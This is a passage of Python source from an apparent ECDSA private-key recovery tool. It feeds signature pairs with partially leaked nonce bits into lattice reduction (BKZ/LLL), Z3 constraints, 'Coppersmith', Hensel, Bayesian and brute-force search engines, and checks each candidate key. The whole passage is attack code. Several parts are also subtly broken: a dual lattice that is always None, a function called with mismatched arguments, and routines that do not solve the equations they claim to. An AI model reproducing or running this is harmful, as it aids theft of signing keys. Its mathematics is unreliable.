        def low_s_normalize(s, N_val): return s if s <= N_val//2 else N_val - s
        def safe_inverse(s, N_val):
            inv = pow(s, -1, N_val)
            if (s * inv) % N_val != 1: raise ValueError("Bad modular inverse")
            return inv
        def fixed256(x): return x & FULL_MASK
        def centered(x, N_val):
            x %= N_val
            return x - N_val if x > N_val//2 else x
        def det_mod(x, N_val): return x % N_val
        def best_sign_match(k, mask, known):
            k1 = fixed256(k); k2 = fixed256(-k)
            c1 = bin((k1 & mask) ^ known).count("1"); c2 = bin((k2 & mask) ^ known).count("1")
            return k1 if c1 <= c2 else k2
        segments = self.extract_bit_gaps(mask)
        total_known_bits = sum(seg["length"] for seg in segments)
        def gap_soft_match(k, known, segments, threshold=0.9):
            score = 0
            for seg in segments:
                pos = seg["shift"]; length = seg["length"]
                seg_mask=((1<<length)-1)<<pos
                kb=(k&seg_mask)>>pos; nb=(known&seg_mask)>>pos
                same=length-bin(kb^nb).count("1")
                score+=same
            return score>=int(threshold*total_known_bits)
        s1,s2=cluster
        r1,s1v,z1=s1.r,s1.s,s1.z
        r2,s2v,z2=s2.r,s2.s,s2.z
        mask=fixed256(mask)
        if mask==0: return None
        s1v=low_s_normalize(s1v,N); s2v=low_s_normalize(s2v,N)
        inv_s1=safe_inverse(s1v,N); inv_s2=safe_inverse(s2v,N)
        u1=centered(det_mod(z1*inv_s1,N),N)
        t1=centered(det_mod(r1*inv_s1,N),N)
        u2=centered(det_mod(z2*inv_s2,N),N)
        t2=centered(det_mod(r2*inv_s2,N),N)
        known_k_val=fixed256(known_k_val)
        total_bits=256; known_bits=bin(mask).count("1")
        bounds_list=self.generate_gap_bounds(segments)
        dims=list(range(5,125))+[246]
        def extract_candidates_and_scan(vectors):
            for v in vectors:
                try:
                    d=det_mod(int(v[3]),N)
                    k1=fixed256(centered(u1+t1*d,N))
                    k2=fixed256(centered(u2+t2*d,N))
                    k1=best_sign_match(k1,mask,known_k_val)
                    k2=best_sign_match(k2,mask,known_k_val)
                    if gap_soft_match(k1,known_k_val,segments) and gap_soft_match(k2,known_k_val,segments):
                        for off in range(1,500):
                            cand=det_mod(d+off,N)
                            if self.verifier.check_key(cand, sig=cluster[0], full_k=None): return cand
                            cand=det_mod(d-off,N)
                            if self.verifier.check_key(cand, sig=cluster[0], full_k=None): return cand
                except Exception:
                    pass
            return None
        for bound_val in bounds_list:
            center=int(known_k_val); low=int(center-bound_val)
            for dim in dims:
                beta_guess=int(min(60, max(25, 0.8*math.sqrt(dim*known_bits))))
                scale=int(fused_scale(bound_val,dim,beta_guess))
                rate_weight=int(scale*math.sqrt(dim))
                high=int(center+rate_weight)
                for embedding_id in range(4):
                    M=IntegerMatrix(dim,dim)
                    M[0,0]=int(N*scale)
                    M[1,0]=int(t1*scale); M[1,3]=int(-scale); M[1,1]=int(high)
                    M[2,0]=int(t2*scale); M[2,3]=int(-scale); M[2,2]=int(high)
                    M[3,0]=int((u1-u2)*scale); M[3,3]=int(high)
                    M[4,0]=int([low,high,(low+high)//2,center][embedding_id])
                    M[4,4]=int(bound_val)
                    for i in range(dim):
                        if M[i,i]==0:
                            M[i,i]=int(rate_weight)
                    bkz_schedule=[int(0.45*dim), int(0.55*dim), int(0.65*dim), min(60,dim)]
                    for block in bkz_schedule:
                        BKZ.reduction(M, BKZ.Param(block_size=max(2,block), max_loops=567))
                    try:
                        Mdual = None
                    except Exception:
                        Mdual = None
                    try:
                        Babai=M.LLL()
                        short_vectors=[Babai.row(i) for i in range(min(dim,6))]
                    except Exception:
                        short_vectors=[]
                    d=BitVec('d',256)
                    solver=Solver()
                    solver.add(((u1+t1*d)^known_k_val)&mask==0)
                    solver.add(((u2+t2*d)^known_k_val)&mask==0)
                    solver.add(d>0,d<N)
                    for v in short_vectors:
                        solver.add(d>=abs(int(v[3])))
                        solver.add(d<=abs(int(v[3]))+bound_val//8)
                    if solver.check()==sat:
                        d_val=solver.model()[d].as_long()
                        for off in range(500):
                            cand=det_mod(d_val+off,N)
                            if self.verifier.check_key(cand, sig=cluster[0], full_k=None): return cand
                            cand=det_mod(d_val-off,N)
                            if self.verifier.check_key(cand, sig=cluster[0], full_k=None): return cand
                    if Mdual:
                        dual_vectors=[Mdual.row(i) for i in range(min(dim,6))]
                        res=extract_candidates_and_scan(dual_vectors)
                        if res:
                            return res
        return None

    def solve(self, cand):
        cluster = cand['cluster']
        mask = cand['mask']
        known_k = cand['known_val']
        try:
            corrected_mask, corrected_val = NoisyLeakageErrorCorrection.correct_and_solve(
                self, cluster, mask, known_k
            )
            if bin(corrected_mask).count('1') > bin(mask).count('1'):
                mask = corrected_mask
                known_k = corrected_val
        except Exception:
            pass
        known_variants = [known_k, (-known_k) % N]
        known_bits = bin(mask).count('1')
        analysis = AdaptiveStrategyPipeline.analyze_problem(cluster, mask, known_bits)
        if len(cluster) == 2:
            for kv in known_variants:
                # GodSig v5.0
                try:
                    res = GodSigMaximumRecoveryEngine.maximum_recovery_solve(
                        self, cluster, mask, kv, max_time=300
                    )
                    if res:
                        return (res, cluster[0], None)
                except Exception:
                    pass
                # NumberTheoretic
                try:
                    res = NumberTheoreticEngine.number_theoretic_solve(
                        self, cluster, mask, kv
                    )
                    if res and self.verifier.check_key(res, sig=cluster[0], full_k=None):
                        return (res, cluster[0], None)
                except Exception:
                    pass
                # Parallel Collision
                try:
                    res = ParallelCollisionEngine.solve_parallel_collision(
                        self, cluster, mask, kv
                    )
                    if res and self.verifier.check_key(res, sig=cluster[0], full_k=None):
                        return (res, cluster[0], None)
                except Exception:
                    pass
                # Slide Reduction
                try:
                    res = SlideReductionEngine.solve_with_slide_reduction(
                        self, cluster, mask, kv
                    )
                    if res and self.verifier.check_key(res, sig=cluster[0], full_k=None):
                        return (res, cluster[0], None)
                except Exception:
                    pass
                # Learning-Augmented
                try:
                    res = LearningAugmentedSearch.learning_augmented_solve(
                        self, cluster, mask, kv
                    )
                    if res and self.verifier.check_key(res, sig=cluster[0], full_k=None):
                        return (res, cluster[0], None)
                except Exception:
                    pass
                # Ensemble Fusion
                try:
                    res = StrategyFusionEngine.ensemble_solve(self, cluster, mask, kv)
                    if res:
                        return (res, cluster[0], None)
                except Exception:
                    pass
                # Fast original strategies
                for strat in [self.solve_two_signatures_OMEGA_SIGNATURE_APOCALYPSE,
                              self.solve_two_signatures_MEGA_HYBRID_ULTRA_opip,
                              self.solve_two_signatures_MEGA_HYBRID_ULTRA_666,
                              self.solve_two_signatures_MEGA_HYBRID_ULTRA_suii,
                              self.solve_two_signatures_MEGA_HYBRID_ULTRA,
                              self.solve_two_signatures_MEGA_FOUR,
                              self.solve_two_signatures_MEGA_HYBRID_sns,
                              self.solve_two_signatures_hybrid_ULTRA,
                              self.solve_two_signatures_hybrid_manual,
                              self.solve_two_signatures_5x5_kannan,
                              self.solve_two_signatures_hybrid,
                              self.solve_two_signatures_specialized,
                              self.solve_two_signatures_unified]:
                    try:
                        res = strat(cluster, mask, kv)
                        if res:
                            return (res, cluster[0], None)
                    except Exception:
                        continue
                # Advanced mathematical strategies
                if analysis.get('use_coppersmith', False):
                    try:
                        s1, s2 = cluster
                        coppersmith_result = CoppersmithSolver.solve_ecdsa_coppersmith(
                            s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, kv
                        )
                        if coppersmith_result:
                            for d_cand in coppersmith_result:
                                d_cand = d_cand % N
                                if self.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                                    return (d_cand, cluster[0], None)
                    except Exception:
                        pass
                if analysis.get('use_hensel', False):
                    try:
                        s1, s2 = cluster
                        hensel_solutions = HenselLifter.lift_ecdsa_solution(
                            s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, kv, max_lift=10
                        )
                        for d_cand in hensel_solutions:
                            d_cand = d_cand % N
                            if self.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                                return (d_cand, cluster[0], None)
                    except Exception:
                        pass
                if analysis.get('use_crissp', False):
                    try:
                        s1, s2 = cluster
                        crissp_result = CRISPPSolver.crissp_search(
                            s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, kv,
                            max_iterations=1000000, confidence_level=0.99
                        )
                        if crissp_result:
                            d_cand = crissp_result % N
                            if self.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                                return (d_cand, cluster[0], None)
                            ext_result = ExtendedSearchEngine.exhaustive_neighbor_search(
                                self.verifier, d_cand, cluster, max_range=500000
                            )
                            if ext_result:
                                return (ext_result, cluster[0], None)
                    except Exception:
                        pass
                if analysis.get('use_bayesian', False):
                    try:
                        bayesian = BayesianInferenceEngine(N)
                        inv_s1 = pow(cluster[0].s, -1, N)
                        inv_s2 = pow(cluster[1].s, -1, N)
                        likelihood_func = bayesian.likelihood_from_signature(cluster[0], kv, mask)
                        bayesian.add_observation(likelihood_func)
                        likelihood_func2 = bayesian.likelihood_from_signature(cluster[1], kv, mask)
                        bayesian.add_observation(likelihood_func2)
                        top_candidates = bayesian.get_top_candidates(n=100)
                        for idx, (d_idx, prob) in enumerate(top_candidates):
                            d_cand = d_idx % N
                            if self.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                                return (d_cand, cluster[0], None)
                            for offset in range(1, 50000):
                                if self.verifier.check_key((d_cand + offset) % N, sig=cluster[0], full_k=None):
                                    return ((d_cand + offset) % N, cluster[0], None)
                                if self.verifier.check_key((d_cand - offset) % N, sig=cluster[0], full_k=None):
                                    return ((d_cand - offset) % N, cluster[0], None)
                            if idx >= 50:
                                break
                    except Exception:
                        pass
                # Extended Lattice (Module/NTRU)
                try:
                    s1, s2 = cluster
                    ext_result = ExtendedLatticeSolvers.solve_with_module_lattice(
                        s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, kv, self.verifier, cluster
                    )
                    if ext_result:
                        return (ext_result, cluster[0], None)
                except Exception:
                    pass
                # k-Tree
                try:
                    s1, s2 = cluster
                    ktree_result = KTreeAlgorithm.apply_to_ecdsa_k_search(
                        s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, kv, k=4
                    )
                    if ktree_result:
                        for d_cand in ktree_result[:100]:
                            d_cand = d_cand % N
                            if self.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                                return (d_cand, cluster[0], None)
                except Exception:
                    pass
                # Advanced Post-Processing
                try:
                    candidates = set()
                    for strat_name in ['solve_two_signatures_OMEGA_SIGNATURE_APOCALYPSE',
                                       'solve_two_signatures_MEGA_HYBRID_ULTRA_opip',
                                       'solve_two_signatures_MEGA_HYBRID_ULTRA_666']:
                        if hasattr(self, strat_name):
                            strat = getattr(self, strat_name)
                            try:
                                res = strat(cluster, mask, kv)
                                if res:
                                    candidates.add(res)
                            except Exception:
                                pass
                    if candidates:
                        res = AdvancedPostProcessingEngine.post_process_candidates(
                            self, list(candidates), cluster, mask, kv
                        )
                        if res:
                            return (res, cluster[0], None)
                except Exception:
                    pass
                # Adaptive Window Search
                try:
                    s1, s2 = cluster
                    window_result = CRISPPSolver.adaptive_window_search(
                        s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, kv,
                        initial_window=N // 10000
                    )
                    if window_result:
                        d_cand = window_result % N
                        if self.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                            return (d_cand, cluster[0], None)
                except Exception:
                    pass
                # Parallel Gradient Descent
                try:
                    s1, s2 = cluster
                    grad_result = ExtendedSearchEngine.parallel_gradient_descent(
                        s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, kv,
                        self.verifier, cluster, num_workers=max(1, cpu_count() // 2),
                        iterations_per_worker=50000
                    )
                    if grad_result:
                        return (grad_result, cluster[0], None)
                except Exception:
                    pass
            return None

        # Multi-signature
        logger.info("[MULTI-SIG] Attempting Enhanced Multi-Signature Fusion...")
        for kv in known_variants:
            try:
                d = MultiSignatureFusionEngine.solve_multi_signature(self, cluster, mask, kv)
                if d:
                    return (d, cluster[0], None)
            except Exception:
                continue
        for kv in known_variants:
            try:
                d = self.SpectreKey(cluster, mask, kv)
                if d:
                    return (d, cluster[0], None)
            except Exception:
                continue
        for kv in known_variants:
            try:
                d = AdaptiveStrategyPipeline.execute_pipeline(
                    self, cluster, mask, kv, analysis
                )
                if d:
                    return (d, cluster[0], None)
            except Exception:
                continue
        return None

# =====================================================================
# ADVANCED MATHEMATICAL ENGINE v3.0
# (Coppersmith, Hensel, CRISSP, Bayesian, etc.)
# =====================================================================

class CoppersmithSolver:
    @staticmethod
    def build_coppersmith_lattice(polynomial_coeffs, N, bound, degree, dim):
        M = IntegerMatrix(dim, dim)
        for i in range(dim - degree):
            for j in range(degree + 1):
                if i + j < dim:
                    coeff = polynomial_coeffs[j] if j < len(polynomial_coeffs) else 0
                    M[i, i + j] = int(coeff * (bound ** j) * (N ** i))
        for j in range(dim):
            M[dim - 1, j] = int((bound ** j))
        for i in range(dim):
            if M[i, i] == 0:
                M[i, i] = int(N)
        return M

    @staticmethod
    def extract_roots_from_lattice(M, N, bound, degree):
        LLL.reduction(M)
        roots = set()
        for i in range(min(5, M.nrows)):
            vec = M[i]
            poly_eval = 0
            for j in range(len(vec)):
                poly_eval = (poly_eval + int(vec[j]) * pow(2, j, N)) % N
            for candidate in range(-int(bound), int(bound) + 1):
                if candidate == 0:
                    continue
                val = sum(c * pow(candidate, idx, N) for idx, c in enumerate([int(v) for v in vec[:degree+1]])) % N
                if val == 0 or val < bound:
                    roots.add(candidate % N)
        return roots

    @staticmethod
    def solve_ecdsa_coppersmith(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        unknown_bits = 256 - bin(mask).count('1')
        if unknown_bits <= 0:
            return None
        target = (s1 * known_val - s2 * known_val - delta_z) % N_val
        def eval_d(d):
            return (d * delta_r - target) % N_val
        bound_val = int(N_val ** (1/3))
        dim = 6
        M = IntegerMatrix(dim, dim)
        scale = int(bound_val * 2)
        M[0,0] = int(N_val * scale)
        M[1,0] = int(delta_r * scale); M[1,1] = int(bound_val)
        M[2,0] = int(target * scale); M[2,2] = 1
        M[3,0] = int(delta_z * scale); M[3,3] = int(bound_val)
        M[4,1] = int(1); M[4,3] = int(-1); M[4,4] = int(bound_val)
        M[5,0] = int((s1 - s2) * scale); M[5,5] = int(bound_val)
        for i in range(dim):
            if M[i,i] == 0:
                M[i,i] = int(bound_val)
        LLL.reduction(M)
        candidates = []
        for i in range(M.nrows):
            d_cand = int(M[i, 1]) % N_val
            if eval_d(d_cand) < bound_val:
                candidates.append(d_cand)
            d_cand = int(M[i, 3]) % N_val
            if eval_d(d_cand) < bound_val:
                candidates.append(d_cand)
        return candidates if candidates else None

class HenselLifter:
    @staticmethod
    def hensel_step(f_val, f_deriv, a, p, k):
        try:
            inv_deriv = pow(int(f_deriv), -1, p)
            correction = (f_val * inv_deriv) % (p ** (k + 1))
            a_new = (a - correction) % (p ** (k + 1))
            return a_new
        except (ValueError, ZeroDivisionError):
            return None

    @staticmethod
    def lift_ecdsa_solution(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, max_lift=8):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return []
        small_primes = [2, 3, 5, 7, 11, 13, 17, 19, 23, 29, 31, 37, 41, 43, 47]
        solutions = []
        for p in small_primes:
            try:
                inv_delta_r = pow(delta_r % p, -1, p)
            except Exception:
                continue
            base_solutions = []
            for d_mod_p in range(p):
                lhs = (delta_r * d_mod_p - delta_z) % p
                if lhs == 0:
                    base_solutions.append(d_mod_p)
            for a0 in base_solutions:
                a = a0
                valid = True
                for k in range(1, min(max_lift, 8)):
                    pk = p ** k
                    f_val = (delta_r * a - delta_z) % pk
                    f_deriv = delta_r % pk
                    a_new = HenselLifter.hensel_step(f_val, f_deriv, a, p, k)
                    if a_new is None:
                        valid = False
                        break
                    a = a_new
                if valid:
                    solutions.append(a)
        return solutions

    @staticmethod
    def crt_combine(solutions, moduli):
        if not solutions or not moduli or len(solutions) != len(moduli):
            return None
        total = 0
        prod = 1
        for m in moduli:
            prod *= m
        for ai, mi in zip(solutions, moduli):
            pi = prod // mi
            inv = pow(pi, -1, mi)
            total += ai * pi * inv
        return total % prod

class PrunedEnumerationEngine:
    @staticmethod
    def compute_gaussian_expected_norm(dim, det_L):
        import math
        gh_factor = (dim / (2 * math.pi * math.e)) ** 0.5
        det_root = det_L ** (1.0 / dim)
        return gh_factor * det_root

    @staticmethod
    def extreme_pruned_enumeration(M, target_norm, dim, timeout=300):
        import math, time
        start_time = time.time()
        G = GSO.Mat(M); G.update_gso()
        r_ii = [G.get_r(i, i) for i in range(dim)]
        sorted_dims = sorted(range(dim), key=lambda i: r_ii[i])
        candidates = []
        def dynamic_bound(level, current_norm):
            remaining = dim - level
            if remaining == 0:
                return target_norm
            scale = math.log(remaining + 1) / math.log(dim + 1)
            return target_norm * (scale ** 0.5)
        def dfs(level, coeffs, current_norm):
            if time.time() - start_time > timeout:
                return
            if level == dim:
                vec = [0] * dim
                for i, c in enumerate(coeffs):
                    vec[sorted_dims[i]] = c
                actual_norm = sum(v**2 for v in vec) ** 0.5
                if actual_norm <= target_norm:
                    candidates.append(tuple(vec))
                return
            bound = dynamic_bound(level, current_norm)
            if current_norm > bound:
                return
            max_coeff = int((bound / (r_ii[sorted_dims[level]] + 1)) ** 0.5) + 1
            max_coeff = min(max_coeff, 50)
            for c in range(-max_coeff, max_coeff + 1):
                new_norm = current_norm + c * c * r_ii[sorted_dims[level]]
                if new_norm <= bound:
                    dfs(level + 1, coeffs + [c], new_norm)
        dfs(0, [], 0)
        return candidates

    @staticmethod
    def progressive_deep_search(M, dim, depth_schedule=[10, 20, 40, 80]):
        import math
        all_candidates = []
        G = GSO.Mat(M); G.update_gso()
        det_L = 1
        for i in range(dim):
            det_L *= G.get_r(i, i)
        det_L = det_L ** 0.5
        target_norm = PrunedEnumerationEngine.compute_gaussian_expected_norm(dim, det_L)
        for depth in depth_schedule:
            if depth > dim:
                depth = dim
            sub_target = target_norm * (depth / dim)
            candidates = PrunedEnumerationEngine.extreme_pruned_enumeration(M, sub_target, depth, timeout=60)
            all_candidates.extend(candidates)
            if len(all_candidates) > 1000:
                break
        return all_candidates

class KTreeAlgorithm:
    @staticmethod
    def build_k_tree(lists, target_sum, N_val, k=4):
        if not lists:
            return []
        def merge_lists(L1, L2, target, mod):
            result = []
            hash_map = {}
            for i, x in enumerate(L1):
                desired = (target - x) % mod
                hash_map[desired] = i
            for j, y in enumerate(L2):
                desired = y % mod
                if desired in hash_map:
                    i = hash_map[desired]
                    result.append((L1[i], y))
            return result
        current_level = lists
        while len(current_level) > 1:
            next_level = []
            for i in range(0, len(current_level) - 1, 2):
                merged = merge_lists(current_level[i], current_level[i + 1],
                                     target_sum if len(current_level) <= 2 else 0,
                                     N_val)
                if merged:
                    sums = [(a + b) % N_val for a, b in merged]
                    next_level.append(sums)
            if len(current_level) % 2 == 1:
                next_level.append(current_level[-1])
            current_level = next_level if next_level else current_level
            if len(current_level) <= 1:
                break
        return current_level[0] if current_level else []

    @staticmethod
    def apply_to_ecdsa_k_search(delta_r, delta_z, N_val, mask, known_val, k=4):
        lists = []
        chunk_size = 64
        for i in range(k):
            chunk_list = []
            start_bit = i * (256 // k)
            end_bit = min((i + 1) * (256 // k), 256)
            for val in range(0, min(2**16, 2**(end_bit - start_bit))):
                adjusted = (val << start_bit) % N_val
                chunk_list.append(adjusted)
            lists.append(chunk_list)
        target = (delta_z * MathUtils.inverse_mod(delta_r, N_val)) % N_val if delta_r != 0 else 0
        return KTreeAlgorithm.build_k_tree(lists, target, N_val, k)

class BayesianInferenceEngine:
    def __init__(self, N_val):
        self.N_val = N_val
        self.prior = None
        self.posterior = None
        self.observations = []

    def set_uniform_prior(self):
        self.prior = [1.0 / self.N_val] * min(100000, self.N_val)

    def set_biased_prior(self, bias_center, bias_spread):
        import math
        prior = []
        for i in range(min(100000, self.N_val)):
            d = i
            prob = math.exp(-((d - bias_center) ** 2) / (2 * bias_spread ** 2))
            prior.append(prob)
        total = sum(prior)
        self.prior = [p / total for p in prior]

    def add_observation(self, likelihood_func):
        if self.prior is None:
            self.set_uniform_prior()
        likelihoods = likelihood_func(list(range(len(self.prior))))
        self.posterior = []
        for p, l in zip(self.prior, likelihoods):
            self.posterior.append(p * l)
        total = sum(self.posterior)
        if total > 0:
            self.posterior = [p / total for p in self.posterior]
        self.prior = self.posterior

    def get_top_candidates(self, n=100):
        if self.posterior is None:
            return []
        indexed = [(i, p) for i, p in enumerate(self.posterior)]
        indexed.sort(key=lambda x: x[1], reverse=True)
        return indexed[:n]

    def likelihood_from_signature(self, sig, expected_k_bits, mask):
        import math
        def likelihood_func(d_candidates):
            likelihoods = []
            for d in d_candidates:
                inv_s = pow(sig.s, -1, self.N_val)
                k_expected = (sig.z * inv_s + d * sig.r * inv_s) % self.N_val
                distance = bin((k_expected & mask) ^ expected_k_bits).count('1')
                prob = math.exp(-distance * 0.5)
                likelihoods.append(prob)
            return likelihoods
        return likelihood_func

class CRISPPSolver:
    @staticmethod
    def crissp_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, max_iterations=100000, confidence_level=0.95):
        import math, random
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        d_approx = (delta_z * inv_delta_r) % N_val
        best_d = None
        best_score = float('inf')
        known_bits_count = bin(mask).count('1')
        expected_matches = known_bits_count
        z_score = 1.96
        margin = z_score * math.sqrt(expected_matches * (1 - 0.5))
        for iteration in range(max_iterations):
            if iteration < max_iterations * 0.1:
                radius = N_val // 1000
            elif iteration < max_iterations * 0.5:
                radius = N_val // 100
            else:
                radius = N_val // 10
            std_dev = radius / 3
            offset = int(random.gauss(0, std_dev))
            d_candidate = (d_approx + offset) % N_val
            inv_s1 = pow(s1, -1, N_val)
            inv_s2 = pow(s2, -1, N_val)
            k1 = (z1 * inv_s1 + d_candidate * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d_candidate * r2 * inv_s2) % N_val
            match1 = bin((k1 & mask) ^ known_val).count('1')
            match2 = bin((k2 & mask) ^ known_val).count('1')
            score = match1 + match2
            lower_bound = expected_matches - margin
            if score < lower_bound:
                continue
            if score < best_score:
                best_score = score
                best_d = d_candidate
                if score < known_bits_count * 0.1:
                    for fine_offset in range(-10000, 10001):
                        d_fine = (d_candidate + fine_offset) % N_val
                        k1_fine = (z1 * inv_s1 + d_fine * r1 * inv_s1) % N_val
                        k2_fine = (z2 * inv_s2 + d_fine * r2 * inv_s2) % N_val
                        if (k1_fine & mask) == known_val and (k2_fine & mask) == known_val:
                            return d_fine
        return best_d

    @staticmethod
    def adaptive_window_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, initial_window=1000000):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        center = (delta_z * inv_delta_r) % N_val
        window = initial_window
        best_result = None
        best_fitness = float('inf')
        for phase in range(20):
            step = max(1, window // 10000)
            for offset in range(-window, window + 1, step):
                d = (center + offset) % N_val
                inv_s1 = pow(s1, -1, N_val)
                inv_s2 = pow(s2, -1, N_val)
                k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
                k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
                fitness = bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
                if fitness < best_fitness:
                    best_fitness = fitness
                    best_result = d
                    if fitness == 0:
                        return d
            if best_fitness < 10:
                window = window // 10
                center = best_result
            else:
                window = window * 2
                center = best_result if best_result else center
            if window > N_val:
                break
        return best_result

class StatisticalAnalyzer:
    @staticmethod
    def shannon_entropy(data):
        import math
        from collections import Counter
        if not data:
            return 0
        counts = Counter(data)
        total = len(data)
        entropy = 0
        for count in counts.values():
            p = count / total
            if p > 0:
                entropy -= p * math.log2(p)
        return entropy

    @staticmethod
    def chi_square_test(observed_bits, expected_prob=0.5):
        n = len(observed_bits)
        ones = observed_bits.count('1')
        zeros = n - ones
        expected = n * expected_prob
        chi_sq = ((ones - expected) ** 2) / expected + ((zeros - expected) ** 2) / expected
        return chi_sq

    @staticmethod
    def cross_correlation_analysis(signatures, N_val):
        correlations = []
        for i in range(len(signatures)):
            for j in range(i + 1, len(signatures)):
                s1, s2 = signatures[i], signatures[j]
                corr_r = (s1.r * s2.r) % N_val
                corr_s = (s1.s * s2.s) % N_val
                corr_z = (s1.z * s2.z) % N_val
                cross = (corr_r + corr_s - corr_z) % N_val
                correlations.append({
                    'pair': (i, j),
                    'cross_value': cross,
                    'r_correlation': corr_r,
                    's_correlation': corr_s,
                    'z_correlation': corr_z
                })
        return correlations

    @staticmethod
    def entropy_based_bit_ranking(signatures, N_val):
        import math
        from collections import Counter
        bit_entropies = []
        for bit_pos in range(256):
            bit_values = []
            for sig in signatures:
                r_bit = (sig.r >> bit_pos) & 1
                s_bit = (sig.s >> bit_pos) & 1
                z_bit = (sig.z >> bit_pos) & 1
                bit_values.extend([r_bit, s_bit, z_bit])
            counts = Counter(bit_values)
            total = len(bit_values)
            entropy = 0
            for count in counts.values():
                p = count / total
                if p > 0:
                    entropy -= p * math.log2(p)
            bit_entropies.append({
                'bit_position': bit_pos,
                'entropy': entropy,
                'predictability': 1 - entropy
            })
        bit_entropies.sort(key=lambda x: x['predictability'], reverse=True)
        return bit_entropies

class AdaptiveStrategyPipeline:
    STRATEGIES_2SIG = [
        'solve_two_signatures_unified',
        'solve_two_signatures_specialized',
        'solve_two_signatures_hybrid',
        'solve_two_signatures_hybrid_manual',
        'solve_two_signatures_5x5_kannan',
        'solve_two_signatures_hybrid_ULTRA',
        'solve_two_signatures_MEGA_FOUR',
        'solve_two_signatures_MEGA_HYBRID_sns',
        'solve_two_signatures_MEGA_HYBRID_ULTRA',
        'solve_two_signatures_MEGA_HYBRID_ULTRA_suii',
        'solve_two_signatures_MEGA_HYBRID_ULTRA_666',
        'solve_two_signatures_MEGA_HYBRID_ULTRA_opip',
        'solve_two_signatures_OMEGA_SIGNATURE_APOCALYPSE',
    ]
    STRATEGIES_MULTI = ['SpectreKey']

    @staticmethod
    def analyze_problem(cluster, mask, known_bits):
        analysis = {
            'signature_count': len(cluster),
            'known_bits': known_bits,
            'unknown_bits': 256 - known_bits,
            'leakage_type': 'unknown',
            'difficulty': 'medium',
            'recommended_strategies': []
        }
        if mask & ((1 << 64) - 1) == (1 << 64) - 1:
            analysis['leakage_type'] = 'LSB'
        elif mask >> 192 == (1 << 64) - 1:
            analysis['leakage_type'] = 'MSB'
        elif bin(mask).count('1') > 128:
            analysis['leakage_type'] = 'distributed_dense'
        else:
            analysis['leakage_type'] = 'distributed_sparse'
        if known_bits >= 200:
            analysis['difficulty'] = 'easy'
            analysis['recommended_strategies'] = [0, 1, 2]
        elif known_bits >= 150:
            analysis['difficulty'] = 'medium'
            analysis['recommended_strategies'] = [0, 1, 2, 3, 4, 5, 6]
        elif known_bits >= 100:
            analysis['difficulty'] = 'hard'
            analysis['recommended_strategies'] = list(range(10))
        else:
            analysis['difficulty'] = 'extreme'
            analysis['recommended_strategies'] = list(range(len(AdaptiveStrategyPipeline.STRATEGIES_2SIG)))
        if analysis['difficulty'] in ['hard', 'extreme']:
            analysis['use_coppersmith'] = True
            analysis['use_hensel'] = True
            analysis['use_crissp'] = True
            analysis['use_bayesian'] = True
        return analysis

    @staticmethod
    def execute_pipeline(solver, cluster, mask, known_k_val, analysis):
        import time
        start_time = time.time()
        max_time_per_strategy = 300
        for strat_idx in analysis['recommended_strategies'][:3]:
            if time.time() - start_time > max_time_per_strategy:
                break
            strategy_name = AdaptiveStrategyPipeline.STRATEGIES_2SIG[strat_idx]
            if hasattr(solver, strategy_name):
                strategy = getattr(solver, strategy_name)
                try:
                    result = strategy(cluster, mask, known_k_val)
                    if result:
                        return result
                except Exception:
                    continue
        if analysis.get('use_coppersmith', False):
            try:
                s1, s2 = cluster
                coppersmith_result = CoppersmithSolver.solve_ecdsa_coppersmith(
                    s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_k_val
                )
                if coppersmith_result:
                    for d_cand in coppersmith_result:
                        if solver.verifier.check_key(d_cand % N, sig=cluster[0], full_k=None):
                            return d_cand % N
            except Exception:
                pass
        for strat_idx in analysis['recommended_strategies'][3:8]:
            if time.time() - start_time > max_time_per_strategy * 2:
                break
            strategy_name = AdaptiveStrategyPipeline.STRATEGIES_2SIG[strat_idx]
            if hasattr(solver, strategy_name):
                strategy = getattr(solver, strategy_name)
                try:
                    result = strategy(cluster, mask, known_k_val)
                    if result:
                        return result
                except Exception:
                    continue
        if analysis.get('use_crissp', False):
            try:
                s1, s2 = cluster
                crissp_result = CRISPPSolver.crissp_search(
                    s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_k_val,
                    max_iterations=500000
                )
                if crissp_result:
                    if solver.verifier.check_key(crissp_result % N, sig=cluster[0], full_k=None):
                        return crissp_result % N
            except Exception:
                pass
        for strat_idx in analysis['recommended_strategies'][8:]:
            if time.time() - start_time > max_time_per_strategy * 3:
                break
            strategy_name = AdaptiveStrategyPipeline.STRATEGIES_2SIG[strat_idx]
            if hasattr(solver, strategy_name):
                strategy = getattr(solver, strategy_name)
                try:
                    result = strategy(cluster, mask, known_k_val)
                    if result:
                        return result
                except Exception:
                    continue
        if analysis['difficulty'] == 'extreme':
            try:
                s1, s2 = cluster
                crissp_result = CRISPPSolver.adaptive_window_search(
